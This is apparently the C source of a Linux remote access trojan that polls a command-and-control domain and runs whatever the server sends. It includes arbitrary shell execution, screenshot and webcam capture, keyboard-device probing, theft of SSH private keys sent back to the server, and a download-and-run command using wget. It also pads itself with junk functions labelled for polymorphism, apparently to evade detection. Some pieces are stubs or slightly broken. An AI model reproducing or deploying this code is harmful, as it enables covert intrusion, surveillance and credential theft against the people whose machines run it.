#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <signal.h>
#include <time.h>
#include <errno.h>
#include <pthread.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <arpa/inet.h>
#include <netdb.h>
#include <ifaddrs.h>
#include <netpacket/packet.h>

#define MAX_BUF 8192
#define C2_PORT 80
#define C2_DOMAIN "c2.ashonlogist.website"
#define C2_PATH_POLL "/api/poll"
#define C2_PATH_RESPOND "/api/respond"
#define POLL_INTERVAL 3

static char agent_id[128] = "";

static int http_connect(void) {
    int sock = socket(AF_INET, SOCK_STREAM, 0);
    if (sock < 0) return -1;
    struct sockaddr_in serv_addr;
    memset(&serv_addr, 0, sizeof(serv_addr));
    serv_addr.sin_family = AF_INET;
    serv_addr.sin_port = htons(C2_PORT);
    if (inet_pton(AF_INET, C2_DOMAIN, &serv_addr.sin_addr) != 1) {
        struct hostent *server = gethostbyname(C2_DOMAIN);
        if (!server) { close(sock); return -1; }
        memcpy(&serv_addr.sin_addr, server->h_addr, server->h_length);
    }
    struct timeval tv = {5, 0};
    setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(sock, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    if (connect(sock, (struct sockaddr*)&serv_addr, sizeof(serv_addr)) < 0) {
        close(sock);
        return -1;
    }
    return sock;
}

static char *http_post(const char *path, const char *body) {
    int sock = http_connect();
    if (sock < 0) return NULL;
    int blen = (int)strlen(body);
    char req[2048];
    int rlen = snprintf(req, sizeof(req),
        "POST %s HTTP/1.1\r\n"
        "Host: %s\r\n"
        "Content-Type: application/json\r\n"
        "Content-Length: %d\r\n"
        "Connection: close\r\n"
        "\r\n"
        "%s",
        path, C2_DOMAIN, blen, body);
    if (send(sock, req, rlen, 0) < 0) { close(sock); return NULL; }
    if (blen > 0 && send(sock, body, blen, 0) < 0) { close(sock); return NULL; }
    char *buf = malloc(MAX_BUF);
    if (!buf) { close(sock); return NULL; }
    int total = 0;
    while (total < MAX_BUF - 1) {
        int n = recv(sock, buf + total, MAX_BUF - 1 - total, 0);
        if (n <= 0) break;
        total += n;
    }
    buf[total] = 0;
    close(sock);
    char *bs = strstr(buf, "\r\n\r\n");
    if (!bs) { free(buf); return NULL; }
    bs += 4;
    char *out = strdup(bs);
    free(buf);
    return out;
}

static char *api_poll(const char *id, const char *dev_json) {
    char body[2048];
    snprintf(body, sizeof body,
        "{\"id\":\"%s\",\"os\":\"Linux\",\"mac\":\"N/A\",%s}",
        id, dev_json ? dev_json + 1 : "");
    return http_post(C2_PATH_POLL, body);
}

static void api_respond(const char *id, const char *resp) {
    char body[4096];
    snprintf(body, sizeof body, "{\"id\":\"%s\",\"response\":\"%s\"}", id, resp);
    char *r = http_post(C2_PATH_RESPOND, body);
    if (r) free(r);
}

/* Junk code for polymorphism */
void ssbivzyznki() {
    int crcnmuwl = 4649;
    int voqhgjwf = 6857;
    int dyetmnmn = 1411;
    dyetmnmn = dyetmnmn * 4 + 6;
    int zfrieotz = 2527;
    zfrieotz = zfrieotz * 5 + 4;
    int qaxigifb = 2834;
    int jiqcjaqx = 612;
    jiqcjaqx = jiqcjaqx * 3 + 1;
    char DwYaAa[] = "uMMNyavCTzAoEuk";
    (void)crcnmuwl; (void)voqhgjwf; (void)zfrieotz; (void)qaxigifb; (void)DwYaAa;
}

void* xlhmikdmoe(void* arg) {
    int delay = 55;
    sleep(delay % 5 + 1);
    return NULL;
}

char* jicrjh(const char* cmd) {
    FILE* fp = popen(cmd, "r");
    if (!fp) return strdup("ERROR");
    char* out = malloc(MAX_BUF);
    if (!out) { pclose(fp); return strdup("ERROR"); }
    out[0] = 0;
    size_t total = 0;
    char chunk[512];
    while (total < MAX_BUF - 1 && fgets(chunk, sizeof(chunk), fp)) {
        size_t n = strlen(chunk);
        if (total + n >= MAX_BUF - 1) n = MAX_BUF - 1 - total;
        memcpy(out + total, chunk, n);
        total += n;
    }
    out[total] = 0;
    pclose(fp);
    return out;
}

char* get_mac_address(void) {
    static char mac[32] = "N/A";
    struct ifaddrs *ifaddr, *ifa;
    if (getifaddrs(&ifaddr) == 0) {
        for (ifa = ifaddr; ifa != NULL; ifa = ifa->ifa_next) {
            if (ifa->ifa_addr && ifa->ifa_addr->sa_family == AF_PACKET) {
                struct sockaddr_ll *s = (struct sockaddr_ll*)ifa->ifa_addr;
                if (s->sll_halen == 6 && strcmp(ifa->ifa_name, "lo") != 0) {
                    snprintf(mac, sizeof(mac), "%02X:%02X:%02X:%02X:%02X:%02X",
                             s->sll_addr[0], s->sll_addr[1], s->sll_addr[2],
                             s->sll_addr[3], s->sll_addr[4], s->sll_addr[5]);
                    break;
                }
            }
        }
        freeifaddrs(ifaddr);
    }
    return mac;
}

char* get_device_info_json(void) {
    char hostname[256] = "unknown";
    gethostname(hostname, sizeof(hostname));
    char* mac = get_mac_address();
    char* info = malloc(512);
    snprintf(info, 512, "\"hostname\":\"%s\",\"mac\":\"%s\",\"browser\":\"N/A\",\"location\":\"N/A\"", hostname, mac);
    return info;
}

int pdhtpdftwnt(void) {
    FILE* fp = fopen("/tmp/rat_beast_pid", "w");
    if (fp) { fprintf(fp, "%d", getpid()); fclose(fp); return 1; }
    return 0;
}

int ccrzzqyucif(void) {
    int i;
    for (i = 0; i < 20; i++) {
        char path[64];
        snprintf(path, sizeof(path), "/dev/input/event%d", i);
        int fd = open(path, O_RDONLY | O_NONBLOCK);
        if (fd >= 0) { close(fd); return i; }
    }
    return -1;
}

void tvgiypoyw(void) {
    system("screencap -p /tmp/screen.png 2>/dev/null");
    if (access("/tmp/screen.png", F_OK) != 0)
        system("ffmpeg -f x11grab -i :0 -frames:v 1 /tmp/screen.png 2>/dev/null");
}

void pglidokwzhhq(void) {
    int fd = open("/dev/dsp", O_WRONLY);
    if (fd >= 0) {
        char snd[1024];
        ssize_t r = read(0, snd, sizeof(snd));
        if (r > 0) write(fd, snd, (size_t)r);
        close(fd);
    }
}

void cmwyowf(void) {
    FILE* fp = fopen("/tmp/rat_creds", "w");
    if (fp) { fprintf(fp, "USERID: %s\n", getenv("USER") ? getenv("USER") : "unknown"); fclose(fp); }
}

void ibldkoplhwch(const char* url) {
    char cmd[1024];
    snprintf(cmd, sizeof(cmd), "wget -O /tmp/rat_dl %s 2>/dev/null && chmod +x /tmp/rat_dl && /tmp/rat_dl &", url);
    system(cmd);
}

void bpbqcakvpdkj(void) {
    system("ffmpeg -f v4l2 -i /dev/video0 -vframes 1 /tmp/rat_webcam.jpg 2>/dev/null");
}

void mumkoim(void) {
    FILE* fp = fopen("/tmp/rat_history.txt", "w");
    if (fp) { fprintf(fp, "History grab requires browser db access\n"); fclose(fp); }
}

char* capture_screen_base64(void) {
    tvgiypoyw();
    FILE* fp = fopen("/tmp/screen.png", "rb");
    if (!fp) return strdup("SCREEN_FAIL");
    fseek(fp, 0, SEEK_END);
    long len = ftell(fp);
    fseek(fp, 0, SEEK_SET);
    if (len <= 0 || len > 4 * 1024 * 1024) { fclose(fp); return strdup("SCREEN_FAIL"); }
    unsigned char* data = malloc(len);
    size_t r = fread(data, 1, len, fp);
    fclose(fp);
    remove("/tmp/screen.png");
    if (r != (size_t)len) { free(data); return strdup("SCREEN_FAIL"); }
    static const char b64[] = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    size_t out_len = 4 * ((len + 2) / 3);
    char* out = malloc(out_len + 1);
    size_t i, j;
    for (i = 0, j = 0; i < len; i += 3, j += 4) {
        unsigned int oa = i < len ? data[i] : 0;
        unsigned int ob = i+1 < len ? data[i+1] : 0;
        unsigned int oc = i+2 < len ? data[i+2] : 0;
        unsigned int t = (oa << 16) | (ob << 8) | oc;
        out[j] = b64[(t >> 18) & 0x3F];
        out[j+1] = b64[(t >> 12) & 0x3F];
        out[j+2] = (i+1 < len) ? b64[(t >> 6) & 0x3F] : '=';
        out[j+3] = (i+2 < len) ? b64[t & 0x3F] : '=';
    }
    out[out_len] = 0;
    free(data);
    return out;
}

void handle_command(const char *cmd) {
    if (strncmp(cmd, "EXEC ", 5) == 0) {
        char* res = jicrjh(cmd + 5);
        api_respond(agent_id, res);
        free(res);
    }
    else if (strcmp(cmd, "KEYLOG_START") == 0) {
        char res[64];
        snprintf(res, sizeof(res), "KEYLOG device: /dev/input/event%d", ccrzzqyucif());
        api_respond(agent_id, res);
    }
    else if (strcmp(cmd, "KEYLOG_STOP") == 0) {
        api_respond(agent_id, "Keylog stopped");
    }
    else if (strcmp(cmd, "GRAB_CREDS") == 0) {
        cmwyowf();
        FILE* fp = fopen("/tmp/rat_creds", "r");
        char* res = strdup("[]");
        if (fp) {
            char buf[512];
            size_t n = fread(buf, 1, sizeof(buf) - 1, fp);
            buf[n] = 0;
            fclose(fp);
            remove("/tmp/rat_creds");
            res = strdup(buf);
        }
        api_respond(agent_id, res);
        free(res);
    }
    else if (strcmp(cmd, "SCREEN") == 0) {
        char* res = capture_screen_base64();
        api_respond(agent_id, res);
        free(res);
    }
    else if (strncmp(cmd, "AUDIO ", 6) == 0) {
        api_respond(agent_id, "AUDIO_FAIL no capture device");
    }
    else if (strcmp(cmd, "SMS") == 0) {
        api_respond(agent_id, "SMS only on Android");
    }
    else if (strcmp(cmd, "LOCATION") == 0) {
        char* res = jicrjh("termux-location 2>/dev/null || echo 'location unavailable'");
        api_respond(agent_id, res);
        free(res);
    }
    else if (strcmp(cmd, "WEBCAM") == 0) {
        bpbqcakvpdkj();
        char* res = access("/tmp/rat_webcam.jpg", F_OK) == 0 ? strdup("Webcam captured") : strdup("WEBCAM_FAIL no device");
        if (access("/tmp/rat_webcam.jpg", F_OK) == 0) remove("/tmp/rat_webcam.jpg");
        api_respond(agent_id, res);
        free(res);
    }
    else if (strcmp(cmd, "HISTORY") == 0) {
        mumkoim();
        FILE* fp = fopen("/tmp/rat_history.txt", "r");
        char* res = strdup("HISTORY_FAIL");
        if (fp) {
            char buf[512];
            size_t n = fread(buf, 1, sizeof(buf) - 1, fp);
            buf[n] = 0;
            fclose(fp);
            remove("/tmp/rat_history.txt");
            res = strdup(buf);
        }
        api_respond(agent_id, res);
        free(res);
    }
    else if (strcmp(cmd, "SSH_GRAB") == 0) {
        char* res = jicrjh("cat ~/.ssh/id_rsa ~/.ssh/authorized_keys /etc/ssh/sshd_config 2>/dev/null");
        api_respond(agent_id, res);
        free(res);
    }
    else if (strncmp(cmd, "DOWNLOAD ", 9) == 0) {
        ibldkoplhwch(cmd + 9);
        api_respond(agent_id, "Download triggered");
    }
    else if (strcmp(cmd, "PING") == 0) {
        api_respond(agent_id, "PONG");
    }
    else if (strcmp(cmd, "KILL") == 0) {
        exit(0);
    }
    else {
        api_respond(agent_id, "UNKNOWN");
    }
}

int main() {
    crypto_init();
    pdhtpdftwnt();
    ssbivzyznki();
    char hostname[256] = "unknown";
    gethostname(hostname, sizeof(hostname));
    snprintf(agent_id, sizeof(agent_id), "linux-%s-%d", hostname, getpid());
    while (1) {
        char* dev = get_device_info_json();
        char body[1024];
        snprintf(body, sizeof(body),
            "{\"id\":\"%s\",\"os\":\"Linux\",\"mac\":\"%s\",%s}",
            agent_id, get_mac_address(), dev ? dev + 1 : "");
        free(dev);
        char* resp = http_post(C2_PATH_POLL, body);
        if (resp) {
            char *pc = strstr(resp, "\"cmd\"");
            if (pc) {
                pc = strchr(pc, ':');
                if (pc) {
                    while (*pc && (*pc==' '||*pc=='\t')) pc++;
                    if (*pc == '\"') {
                        pc++;
                        char cmd[256];
                        int ci = 0;
                        while (*pc && *pc != '\"' && ci < 255) cmd[ci++] = *pc++;
                        cmd[ci] = 0;
                        if (cmd[0] && strcmp(cmd, "null") != 0) handle_command(cmd);
                    }
                }
            }
            free(resp);
        }
        sleep(POLL_INTERVAL);
    }
    return 0;
}

void crypto_init(void) {}
void PLPOXDUI_junk() {
    int MNHSXi = 244;
    char ZAxqmhwB[] = "yRmaMWZgqHkzfhQcbdaF";
    MNHSXi = 8;
    for(int i=0; i<1; i++) { MNHSXi++; }
}